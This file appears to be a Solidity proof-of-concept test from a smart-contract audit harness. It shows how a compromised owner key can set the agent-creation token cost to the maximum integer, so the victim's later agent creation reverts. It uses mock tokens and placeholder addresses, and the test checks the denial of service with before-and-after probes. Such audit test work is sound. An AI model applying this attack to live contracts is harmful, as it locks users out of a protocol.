// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_432_L02_r4 is ExhibitHarness {
    address internal attacker = address(0xBEEF);
    address internal victim = address(0xCAFE);
    bytes32 internal constant PID1 = keccak256("project-one");
    bytes32 internal constant PID2 = keccak256("project-two");

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Compromised owner key takes over ownership
        blueprint.transferOwnership(attacker);
    }

    function _data(bytes32 pid) private view returns (bytes memory) {
        return abi.encodeWithSignature(
            "createAgentWithToken(bytes32,string,address,string,address)",
            pid,
            "proposal",
            address(0),
            "https://server",
            address(mockToken)
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));

        _setup();

        // Probe 1: legitimate agent creation succeeds
        vm.prank(victim);
        bool okBefore = _probe("createAgent", address(blueprint), _data(PID1));
        assertTrue(okBefore, "probe before should succeed");

        // Attack: compromised owner sets cost to type(uint256).max
        vm.prank(attacker);
        blueprint.setCreateAgentTokenCost(address(mockToken), type(uint256).max);

        // Probe 2: fresh legitimate agent creation now reverts
        vm.prank(victim);
        bool okAfter = _probe("createAgent", address(blueprint), _data(PID2));
        assertFalse(okAfter, "probe after should revert");
    }
}
